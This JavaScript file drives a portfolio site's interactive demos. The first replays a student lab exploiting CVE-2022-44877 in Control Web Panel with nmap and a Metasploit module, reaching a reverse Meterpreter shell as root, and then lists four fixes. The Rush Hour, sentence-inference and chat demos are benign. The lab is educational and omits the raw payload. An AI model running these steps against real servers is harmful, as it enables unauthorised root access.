// Lo que se puede tocar en las fichas de "Más trabajos" (data.js → works): la repetición del laboratorio de
// ciberseguridad, el Rush Hour, el juego de las dos frases y el chat del amigo invisible. Como en demos.js,
// cada una recibe un contenedor y devuelve una función para limpiarse al cerrar la ficha.
const esc = (s) => String(s ?? '').replace(/[&<>"']/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' })[c]);
const still = () => window.matchMedia('(prefers-reduced-motion: reduce)').matches;

// temporizadores que se cancelan todos juntos (al cerrar o al empezar de nuevo)
function clock() {
  const ids = new Set();
  return {
    wait: (ms) => new Promise((ok) => {
      const id = setTimeout(() => {
        ids.delete(id);
        ok();
      }, ms);
      ids.add(id);
    }),
    stop() {
      ids.forEach(clearTimeout);
      ids.clear();
    },
  };
}

// ═════════════ El laboratorio del CVE-2022-44877 ═════════════
// Las órdenes y las salidas son las de la memoria y el vídeo de la práctica, recortadas ("…" donde falta algo).
// La petición maliciosa no se enseña: la manda Metasploit por dentro, igual que en el laboratorio.
const KALI = '┌──(kali㉿kali)-[~]\n└─$ ';
const MSF = 'msf > ';
const LAB = [
  {
    name: 'Buscar el servidor', say: 'Miro qué hay en la red. Sale una máquina con muchos servicios abiertos; el puerto 2030 es el del panel de hosting.',
    run: [{ ps: KALI, cmd: 'nmap 10.0.2.0/24 --exclude 10.0.2.4', out: ['Nmap scan report for 10.0.2.15', 'PORT      STATE  SERVICE', '22/tcp    open   ssh', '80/tcp    open   http', ['hot', '2030/tcp  open   device2'], '3306/tcp  open   mysql', ['dim', '…         (otros diez puertos)'], 'Nmap done: 255 IP addresses (2 hosts up) scanned in 7.77 seconds'] }],
  },
  {
    name: 'Encontrar el exploit', say: 'Metasploit ya trae un módulo para este CVE. Lo cargo y le digo a qué máquina apunta.',
    run: [
      { ps: KALI, cmd: 'msfconsole', out: [['dim', '=[ metasploit v6.4.135-dev ]']] },
      { ps: MSF, cmd: 'search 2022-44877', out: [['hot', '0  exploit/linux/http/control_web_panel_login_cmd_exec'], '   2023-01-05  excellent'] },
      { ps: MSF, cmd: 'use 0', out: [] },
      { ps: MSF, cmd: 'set RHOST 10.0.2.15', out: ['RHOST => 10.0.2.15'] },
    ],
  },
  {
    name: 'Comprobar el fallo', say: 'Antes de atacar compruebo que de verdad es vulnerable. Lo es: el panel ejecuta lo que le mandes, sin haber iniciado sesión.',
    run: [{ ps: MSF, cmd: 'check', out: [['ok', '[+] 10.0.2.15:2031 - The target appears to be vulnerable. Successfully tested command injection.']] }],
  },
  {
    name: 'Entrar', say: 'Dentro, y como root, porque el panel corre como root. No hay nada que no pueda tocar.',
    run: [
      { ps: MSF, cmd: 'exploit', out: ['[*] Started reverse TCP handler on 10.0.2.4:4444', ['dim', '…'], ['ok', '[*] Meterpreter session 1 opened (10.0.2.4:4444 -> 10.0.2.15:43960)']] },
      { ps: 'meterpreter > ', cmd: 'shell', out: [] },
      { ps: '', cmd: 'whoami', out: [['hot', 'root']] },
      { ps: '', cmd: 'id', out: ['uid=0(root) gid=0(root) groups=0(root)'] },
    ],
    victim: 'in',
  },
  {
    name: 'Dejar la prueba', say: 'Mando un aviso a todas las sesiones abiertas del servidor. Quien esté delante lo ve en su pantalla.',
    run: [{ ps: '', cmd: 'wall "Vulnerabilidad explotada"', out: [] }],
    victim: 'wall',
  },
];
// cómo se cierra (las cuatro medidas de la memoria) y qué evita cada una
const FIXES = [
  ['Actualizar el panel', 'a la 0.9.8.1147 o posterior', 'El fallo desaparece.'],
  ['Cerrar el 2030 y el 2031', 'solo IPs autorizadas o VPN', 'Desde fuera, el panel ni se ve.'],
  ['Quitarle el root', 'que el panel no corra como root', 'Aunque entren, no mandan en la máquina.'],
  ['Cambiar CentOS 7', 'por AlmaLinux o Rocky Linux', 'CentOS 7 ya no recibe parches; estos sí.'],
];
const LOCK = '<svg viewBox="0 0 16 16" shape-rendering="crispEdges" aria-hidden="true"><path class="sh" d="M4 8V4h2V2h4v2h2v4h-2V4H6v4z"/><path class="bd" d="M2 8h12v7H2z"/><path class="kh" d="M7 10h2v3H7z"/></svg>';

function cve(root) {
  const T = clock();
  const steps = [...LAB.map((s) => s.name), 'Cerrar el agujero'];
  root.innerHTML = `
    <div class="lab">
      <ol class="lab-steps">${steps.map((s, i) => `<li data-i="${i}"><b>${i + 1}</b><span>${esc(s)}</span></li>`).join('')}</ol>
      <div class="lab-main">
        <div class="lab-win lab-kali"><header><i></i>kali · 10.0.2.4 <small>atacante</small></header><pre class="lab-out" role="log" aria-label="Terminal de Kali" tabindex="0"></pre></div>
        <div class="lab-win lab-vic"><header><i></i>cwp-victim.lab<span class="lab-ip"> · 10.0.2.15</span> <small>víctima</small></header><div class="lab-scr"></div></div>
        <div class="lab-next"><p aria-live="polite"></p><button type="button"></button></div>
      </div>
    </div>`;
  const $ = (s) => root.querySelector(s);
  const out = $('.lab-out');
  const vic = $('.lab-vic');
  const scr = $('.lab-scr');
  const say = $('.lab-next p');
  const btn = $('.lab-next button');
  const items = [...root.querySelectorAll('.lab-steps li')];
  let at = 0;
  let busy = false;
  let done = new Set();

  const mark = () => items.forEach((li, i) => {
    li.className = i < at ? 'ok' : i === at ? 'now' : '';
    if (i === at) li.setAttribute('aria-current', 'step');
    else li.removeAttribute('aria-current');
  });
  const print = (cls, text) => {
    const s = document.createElement('span');
    if (cls) s.className = cls;
    s.textContent = text;
    out.append(s);
    out.scrollTop = out.scrollHeight;
    return s;
  };
  // la línea en la que se va a escribir la próxima orden, con su cursor
  const prompt = (r) => {
    if (!r) return;
    if (r.ps) print('ps', r.ps);
    print('cur', '');
  };
  const screen = (state) => {
    vic.dataset.s = state;
    scr.innerHTML = {
      up: 'CentOS 7.9 · Control Web Panel 0.9.8.1146<br><span class="dim">Todo normal.</span>',
      in: 'CentOS 7.9 · Control Web Panel 0.9.8.1146<br><span class="hot">Hay alguien dentro con permisos de root.</span>',
      wall: '<span class="dim">Broadcast message from root@cwp-victim.lab (Sat Oct 15 12:02:58 2022):</span><br><b>Vulnerabilidad explotada</b>',
    }[state];
  };
  // el paso siguiente: qué se va a escribir (se ve en el botón) o, al final, cerrarlo
  function offer() {
    mark();
    btn.innerHTML = at < LAB.length ? `<span>▶</span> <code>${esc(LAB[at].run[0].cmd)}</code>` : 'Cerrar el agujero';
    btn.hidden = false;
    if (at === 0) say.textContent = 'Soy el atacante, en mi propia red virtual. Dale para escribir la primera orden.';
  }
  async function play() {
    if (busy || at >= LAB.length) return;
    busy = true;
    btn.disabled = true;
    const step = LAB[at];
    const fast = still();
    for (const [n, r] of step.run.entries()) {
      out.querySelector('.cur')?.remove();
      const c = print('cmd', '');
      for (const ch of fast ? [r.cmd] : r.cmd) {
        c.textContent += ch;
        out.scrollTop = out.scrollHeight;
        await T.wait(fast ? 0 : 17);
      }
      print('', '\n');
      await T.wait(fast ? 0 : 260);
      for (const l of r.out) {
        const [cls, text] = Array.isArray(l) ? l : ['', l];
        print(cls, `${text}\n`);
        await T.wait(fast ? 0 : 75);
      }
      await T.wait(fast ? 0 : 220);
      if (n === step.run.length - 1) print('', '\n');
      prompt(step.run[n + 1] ?? LAB[at + 1]?.run[0]);
    }
    if (step.victim) screen(step.victim);
    say.textContent = step.say;
    at++;
    busy = false;
    btn.disabled = false;
    offer();
    // (el foco vuelve al botón: con Intro se hace el laboratorio entero)
    btn.focus({ preventScroll: true });
  }
  function fixes() {
    btn.hidden = true;
    vic.classList.add('fixing');
    scr.innerHTML = `<ul class="lab-fix">${FIXES.map(([a, b], i) => `<li><button type="button" data-f="${i}" aria-pressed="false"><i aria-hidden="true"></i><span><b>${esc(a)}</b> ${esc(b)}</span></button></li>`).join('')}</ul>`;
    say.textContent = 'Ahora, del otro lado: aplica las cuatro medidas en el servidor.';
    root.querySelector('.lab').classList.add('end');
    scr.querySelector('button').focus({ preventScroll: true });
  }
  function fix(b) {
    const i = +b.dataset.f;
    if (done.has(i)) return;
    done.add(i);
    b.setAttribute('aria-pressed', 'true');
    say.textContent = FIXES[i][2];
    if (done.size < FIXES.length) return;
    at = steps.length;
    mark();
    vic.dataset.s = 'closed';
    say.textContent = `${FIXES[i][2]} Con las cuatro, el servidor queda cerrado.`;
    btn.innerHTML = 'Repetir el laboratorio';
    btn.hidden = false;
    // (el candado del servidor de la vitrina se cierra, y cuenta como logro)
    window.dispatchEvent(new CustomEvent('cuarto:cve', { detail: 'closed' }));
    window.dispatchEvent(new CustomEvent('restory:logro', { detail: 'cve' }));
  }
  function reset() {
    T.stop();
    at = 0;
    busy = false;
    done = new Set();
    out.textContent = '';
    vic.classList.remove('fixing');
    root.querySelector('.lab').classList.remove('end');
    btn.disabled = false;
    screen('up');
    prompt(LAB[0].run[0]);
    offer();
  }
  btn.addEventListener('click', () => (at >= steps.length ? reset() : at === LAB.length ? fixes() : play()));
  scr.addEventListener('click', (e) => {
    const b = e.target.closest('[data-f]');
    if (b) fix(b);
  });
  vic.querySelector('header').insertAdjacentHTML('beforeend', LOCK);
  reset();
  return () => T.stop();
}

// ═════════════ Rush Hour ═════════════
// Un tablero son 36 letras, de izquierda a derecha y de arriba abajo: "o" es hueco y la A, el coche rojo, que
// sale por la derecha de la tercera fila. Las soluciones y sus números son lo que devuelve el programa de
// verdad: java -jar rushhour.jar solver -s "<tablero>" --strategy BFS --stats
// Un movimiento es la letra del coche y cuántas casillas (positivo: a la derecha o hacia arriba).
export const BOARDS = [
  { name: '1', cells: 'GGGCooDEECooDAACooooIoooFFIBBJooHHoJ', bfs: { path: 'H-1 J+4 B+1 C-3 A+3', cost: 18, seen: 809 }, ucs: { path: 'J+4 H+2 B+1 C-3 A+3', cost: 17, seen: 280 } },
  { name: '2', cells: 'oooJFFooCJGBAACoGBoDCooIoDoHoIoooHEE', bfs: { path: 'C-2 G-2 J-1 F-3 B+1 J+1 A+4', cost: 28, seen: 4406 }, ucs: { path: 'J-2 F-4 C-2 G-2 J+2 B+1 A+4', cost: 25, seen: 2534 } },
  { name: '3', cells: 'oHoEEooHooFooAACFooBBCGooooDGooooDGo', bfs: { path: 'E+1 C+2 A+1 B+1 H-3 A-1 C-1 E-3 C+1 F+1 A+3', cost: 48, seen: 277 }, ucs: { path: 'E+1 C+2 A+1 B+1 H-4 A-2 C-1 E-4 C+1 F+1 A+4', cost: 44, seen: 273 } },
];
const N = 6;
export const PAINT = { A: '#ff4b4b', B: '#5aa9ff', C: '#ffc14d', D: '#5df2a0', E: '#c08bff', F: '#ff9ee0', G: '#5df2ff', H: '#ff9a4d', I: '#b8c0e8', J: '#8fd14f' };
// las letras del tablero → coches { id, r, c, len, dir } (dir 0: horizontal · 1: vertical)
export function readBoard(cells) {
  const cars = {};
  [...cells].forEach((ch, i) => {
    if (ch === 'o') return;
    const r = Math.floor(i / N);
    const c = i % N;
    if (!cars[ch]) cars[ch] = { id: ch, r, c, len: 1, dir: 0 };
    else {
      cars[ch].len++;
      if (r !== cars[ch].r) cars[ch].dir = 1;
    }
  });
  return Object.values(cars);
}
// cuántas casillas puede moverse un coche hacia atrás y hacia delante
export function room(cars, car) {
  const busy = new Set();
  for (const o of cars) if (o !== car) for (let k = 0; k < o.len; k++) busy.add((o.r + (o.dir ? k : 0)) * N + o.c + (o.dir ? 0 : k));
  const free = (p) => p >= 0 && p < N && !busy.has(car.dir ? p * N + car.c : car.r * N + p);
  const p0 = car.dir ? car.r : car.c;
  let lo = 0;
  let hi = 0;
  while (free(p0 + lo - 1)) lo--;
  while (free(p0 + car.len + hi)) hi++;
  return [lo, hi];
}
export const solved = (cars) => {
  const a = cars.find((x) => x.id === 'A');
  return a.c + a.len === N;
};

function rushhour(root) {
  const T = clock();
  root.innerHTML = `
    <div class="rh">
      <div class="rh-side rh-l">
        <p class="rh-k">Tablero</p><div class="rh-lv" role="radiogroup" aria-label="Tablero">${BOARDS.map((b, i) => `<button type="button" role="radio" data-b="${i}">${b.name}</button>`).join('')}</div>
        <p class="rh-k">Movimientos</p><p class="rh-n" aria-live="polite">0</p><p class="rh-min"></p>
        <button type="button" class="rh-re">Reiniciar</button>
      </div>
      <div class="rh-board" aria-label="Tablero de 6 por 6"><span class="rh-exit" aria-hidden="true">salida</span><div class="rh-win" aria-live="polite" hidden></div></div>
      <div class="rh-side rh-r">
        <p class="rh-k">Que lo resuelva el programa</p>
        <button type="button" data-s="bfs"><b>Por anchura</b> BFS</button>
        <button type="button" data-s="ucs"><b>Por coste</b> UCS</button>
        <p class="rh-sol" aria-live="polite"></p>
      </div>
    </div>`;
  const $ = (s) => root.querySelector(s);
  const boardEl = $('.rh-board');
  const winEl = $('.rh-win');
  const solEl = $('.rh-sol');
  let level = 0;
  let cars = [];
  let moves = 0;
  let auto = false;
  let over = false;
  const els = new Map();
  const place = (car, off = 0) => {
    const el = els.get(car.id);
    el.style.setProperty('--r', car.r + (car.dir ? off : 0));
    el.style.setProperty('--c', car.c + (car.dir ? 0 : off));
  };
  const count = () => ($('.rh-n').textContent = moves);
  function load(i = level) {
    T.stop();
    level = i;
    auto = over = false;
    moves = 0;
    cars = readBoard(BOARDS[i].cells);
    els.forEach((el) => el.remove());
    els.clear();
    for (const car of cars) {
      const el = document.createElement('button');
      el.type = 'button';
      el.className = `rh-car${car.dir ? ' v' : ''}${car.id === 'A' ? ' me' : ''}`;
      el.dataset.id = car.id;
      el.setAttribute('aria-label', `Coche ${car.id}${car.id === 'A' ? ' (el rojo)' : ''}, ${car.dir ? 'arriba y abajo' : 'izquierda y derecha'}`);
      el.style.cssText = `--p:${PAINT[car.id] ?? '#b8c0e8'};--len:${car.len}`;
      el.innerHTML = `<i></i><span>${car.id}</span>`;
      boardEl.append(el);
      els.set(car.id, el);
      place(car);
    }
    root.querySelectorAll('[data-b]').forEach((b) => b.setAttribute('aria-checked', String(+b.dataset.b === i)));
    $('.rh-min').textContent = `mínimo: ${BOARDS[i].bfs.path.split(' ').length}`;
    solEl.innerHTML = '';
    winEl.hidden = true;
    boardEl.classList.remove('out');
    count();
  }
  function move(car, n) {
    if (!n) return;
    if (car.dir) car.r += n;
    else car.c += n;
    moves++;
    place(car);
    count();
    if (solved(cars)) finish();
  }
  async function finish() {
    over = true;
    const best = BOARDS[level].bfs.path.split(' ').length;
    const byProgram = auto;
    const n = moves;
    await T.wait(260);
    boardEl.classList.add('out');
    await T.wait(620);
    auto = false;
    winEl.innerHTML = `<b>¡Fuera!</b><span>${byProgram ? `${n} movimientos.` : n <= best ? `En ${n}, el mínimo: ni el programa lo hace en menos.` : `En ${n} movimientos. El programa lo saca en ${best}.`}</span><div><button type="button" data-w="again">Otra vez</button>${level < BOARDS.length - 1 ? '<button type="button" data-w="next">Siguiente tablero</button>' : ''}</div>`;
    winEl.hidden = false;
  }
  async function solve(kind) {
    load();
    auto = true;
    const s = BOARDS[level][kind];
    const path = s.path.split(' ');
    solEl.innerHTML = `<span class="rh-path">${path.map((m) => `<i>${m.replace('-', '−')}</i>`).join(' ')}</span><span>${path.length} movimientos</span><span>coste ${s.cost}</span><span>${s.seen.toLocaleString('es-ES')} estados mirados</span>`;
    const marks = [...solEl.querySelectorAll('i')];
    for (let i = 0; i < path.length; i++) {
      await T.wait(still() ? 120 : 520);
      marks[i].classList.add('on');
      const car = cars.find((c) => c.id === path[i][0]);
      move(car, +path[i].slice(1) * (car.dir ? -1 : 1));
    }
  }
  // arrastrar un coche: se mueve por su carril hasta donde deje el siguiente
  let drag = null;
  boardEl.addEventListener('pointerdown', (e) => {
    const el = e.target.closest('.rh-car');
    if (!el || auto || over) return;
    const car = cars.find((c) => c.id === el.dataset.id);
    const [lo, hi] = room(cars, car);
    drag = { el, car, lo, hi, x: e.clientX, y: e.clientY, cell: boardEl.clientWidth / N, off: 0 };
    el.setPointerCapture(e.pointerId);
    el.classList.add('drag');
  });
  boardEl.addEventListener('pointermove', (e) => {
    if (!drag) return;
    const d = (drag.car.dir ? e.clientY - drag.y : e.clientX - drag.x) / drag.cell;
    drag.off = Math.max(drag.lo, Math.min(drag.hi, d));
    place(drag.car, drag.off);
  });
  const drop = () => {
    if (!drag) return;
    const { el, car, off } = drag;
    drag = null;
    el.classList.remove('drag');
    place(car);
    move(car, Math.round(off));
  };
  boardEl.addEventListener('pointerup', drop);
  boardEl.addEventListener('pointercancel', drop);
  // con el teclado: el coche con el foco, con las flechas de su carril
  boardEl.addEventListener('keydown', (e) => {
    const el = e.target.closest('.rh-car');
    const d = { ArrowLeft: [0, -1], ArrowRight: [0, 1], ArrowUp: [1, -1], ArrowDown: [1, 1] }[e.key];
    if (!el || !d) return;
    e.preventDefault();
    const car = cars.find((c) => c.id === el.dataset.id);
    const [lo, hi] = room(cars, car);
    if (!auto && !over && car.dir === d[0] && d[1] >= lo && d[1] <= hi) move(car, d[1]);
  });
  root.addEventListener('click', (e) => {
    const b = e.target.closest('button');
    if (!b) return;
    if (b.dataset.b) load(+b.dataset.b);
    else if (b.dataset.s) solve(b.dataset.s);
    else if (b.classList.contains('rh-re') || b.dataset.w === 'again') load();
    else if (b.dataset.w === 'next') load(level + 1);
  });
  load(0);
  return () => T.stop();
}

// ═════════════ ¿Se contradicen? (0-AiDea) ═════════════
// Frases de ejemplo, escritas para la web. La última va en otro idioma: el modelo lo hace en quince.
const OPTIONS = [['si', 'Se deduce'], ['no', 'Se contradicen'], ['q', 'No se puede saber']];
const PAIRS = [
  { a: 'El tren salió a su hora, pero llegó con treinta minutos de retraso.', b: 'El tren llegó tarde.', ok: 'si', why: 'Si llegó con retraso, llegó tarde.' },
  { a: 'En la biblioteca no queda ningún sitio libre.', b: 'Quedan mesas vacías en la biblioteca.', ok: 'no', why: 'Las dos no pueden ser verdad a la vez.' },
  { a: 'Marta se ha comprado una bicicleta.', b: 'Marta va en bicicleta a trabajar.', ok: 'q', why: 'Puede que sí y puede que no: la primera frase no lo dice.' },
  { a: 'Der Hund hat den ganzen Kuchen gefressen.', b: 'Es ist noch Kuchen übrig.', ok: 'no', why: 'En alemán: «El perro se ha comido toda la tarta» y «Todavía queda tarta».' },
];
function nli(root) {
  let i = 0;
  let hits = 0;
  const show = () => {
    const p = PAIRS[i];
    root.innerHTML = `
      <div class="nl">
        <p class="nl-top"><span>${i + 1} de ${PAIRS.length}</span>${i === PAIRS.length - 1 ? '<b>Y ahora, en alemán</b>' : ''}</p>
        <div class="nl-talk"><p class="nl-a">${esc(p.a)}</p><p class="nl-b">${esc(p.b)}</p></div>
        <p class="nl-q">¿Qué pasa con la segunda frase?</p>
        <div class="nl-opts">${OPTIONS.map(([k, t]) => `<button type="button" data-k="${k}">${t}</button>`).join('')}</div>
        <div class="nl-res" aria-live="polite"></div>
      </div>`;
  };
  const end = () => {
    root.innerHTML = `
      <div class="nl nl-end">
        <p class="nl-score"><b>${hits} de ${PAIRS.length}</b></p>
        <p>El modelo del equipo acierta 2 de cada 3 (0,676). Respondiendo al azar acertaría 1 de cada 3.</p>
        <button type="button" data-k="again">Otra vez</button>
      </div>`;
    root.querySelector('button').focus({ preventScroll: true });
  };
  const click = (e) => {
    const b = e.target.closest('button');
    if (!b) return;
    if (b.dataset.k === 'again') {
      i = hits = 0;
      return show();
    }
    if (b.dataset.k === 'next') {
      i++;
      return i < PAIRS.length ? show() : end();
    }
    const p = PAIRS[i];
    const good = b.dataset.k === p.ok;
    if (good) hits++;
    root.querySelectorAll('.nl-opts button').forEach((x) => {
      x.disabled = true;
      if (x.dataset.k === p.ok) x.classList.add('ok');
      else if (x === b) x.classList.add('bad');
    });
    root.querySelector('.nl-talk').dataset.r = p.ok;
    root.querySelector('.nl-res').innerHTML = `<p><b>${good ? 'Eso es.' : `No: ${OPTIONS.find((o) => o[0] === p.ok)[1].toLowerCase()}.`}</b> ${esc(p.why)}</p><button type="button" data-k="next">${i < PAIRS.length - 1 ? 'Siguiente' : 'Ver el resultado'}</button>`;
    root.querySelector('.nl-res button').focus({ preventScroll: true });
  };
  root.addEventListener('click', click);
  show();
  return () => root.removeEventListener('click', click);
}

// ═════════════ El chat del amigo invisible ═════════════
// El mismo mensaje en los dos móviles: quien escribe sabe a quién; quien lo recibe solo ve un animal, y en
// cada conversación es uno distinto
const pix = (rows, pal) => `<svg viewBox="0 0 10 9" shape-rendering="crispEdges" aria-hidden="true">${rows.flatMap((row, y) => [...row].map((ch, x) => (pal[ch] ? `<rect x="${x}" y="${y}" width="1.02" height="1.02" fill="${pal[ch]}"/>` : ''))).join('')}</svg>`;
const K = '#1b1530';
const BEASTS = [
  ['Zorro', '#ff8a3d', pix(['o........o', 'oo......oo', 'owo....owo', 'oooooooooo', 'ookooookoo', 'oowwoowwoo', '.wwwwwwww.', '..wwkkww..', '....ww....'], { o: '#ff8a3d', w: '#fff3e0', k: K })],
  ['Búho', '#d9a05b', pix(['b........b', 'bb......bb', 'bbbbbbbbbb', 'bwwwbbwwwb', 'bwkwbbwkwb', 'bwwwyywwwb', 'bbbbyybbbb', 'bccccccccb', '.bccccccb.'], { b: '#a87445', c: '#e3c394', y: '#ffc14d', w: '#ffffff', k: K })],
  ['Rana', '#6fd06a', pix(['.ggg..ggg.', '.gwg..gwg.', '.gkg..gkg.', 'gggggggggg', 'gggggggggg', 'gkggggggkg', 'ggkkkkkkgg', '.gggggggg.', '..llllll..'], { g: '#6fd06a', l: '#c9efb4', w: '#ffffff', k: K })],
];
const CHATS = [['Ana', 'A'], ['Bruno', 'B'], ['Carla', 'C']];
const LINES = ['¿Qué talla usas?', '¿Dulce o salado?', 'Te va a encantar'];
const REPLIES = ['¿Quién eres?', 'Dame una pista', 'Creo que ya sé quién eres… o no'];
function chat(root) {
  const T = clock();
  const beasts = BEASTS.map((b) => [Math.random(), b]).sort((a, b) => a[0] - b[0]).map((x) => x[1]);
  const talks = CHATS.map(() => []);
  let who = 0;
  root.innerHTML = `
    <div class="ch">
      <section class="ch-ph"><header>Tu móvil</header>
        <div class="ch-to" role="radiogroup" aria-label="Escribir a">${CHATS.map(([n], i) => `<button type="button" role="radio" data-w="${i}">${n}</button>`).join('')}</div>
        <div class="ch-log" data-side="me"></div>
        <div class="ch-say">${LINES.map((l, i) => `<button type="button" data-l="${i}">${esc(l)}</button>`).join('')}</div>
      </section>
      <section class="ch-ph ch-you"><header></header><div class="ch-id"></div><div class="ch-log" data-side="you" aria-live="polite"></div></section>
    </div>`;
  const $ = (s) => root.querySelector(s);
  const bubble = (m, side) => `<p class="${(m.me ? 'me' : 'you') === side ? 'out' : 'in'}">${esc(m.t)}</p>`;
  function render() {
    const [name] = CHATS[who];
    const [beast, color, svg] = beasts[who];
    root.querySelectorAll('[data-w]').forEach((b) => b.setAttribute('aria-checked', String(+b.dataset.w === who)));
    $('.ch-you header').textContent = `El móvil de ${name}`;
    $('.ch-you').style.setProperty('--b', color);
    $('.ch-id').innerHTML = `${svg}<div><b>${beast}</b><span>¿quién será?</span></div>`;
    const talk = talks[who];
    for (const side of ['me', 'you']) {
      const log = $(`[data-side="${side}"]`);
      log.innerHTML = talk.length ? talk.map((m) => bubble(m, side)).join('') : `<em>${side === 'me' ? `Escríbele algo a ${name}.` : 'Sin mensajes.'}</em>`;
      log.scrollTop = log.scrollHeight;
    }
  }
  root.addEventListener('click', async (e) => {
    const b = e.target.closest('button');
    if (!b) return;
    if (b.dataset.w) {
      who = +b.dataset.w;
      return render();
    }
    const at = who;
    talks[at].push({ me: true, t: LINES[+b.dataset.l] });
    render();
    const n = talks[at].filter((m) => !m.me).length;
    if (n >= REPLIES.length || talks[at].waiting) return;
    talks[at].waiting = true;
    await T.wait(still() ? 200 : 1100);
    talks[at].waiting = false;
    talks[at].push({ me: false, t: REPLIES[n] });
    render();
  });
  render();
  return () => T.stop();
}

export const WORK_DEMOS = { cve, rushhour, nli, chat };
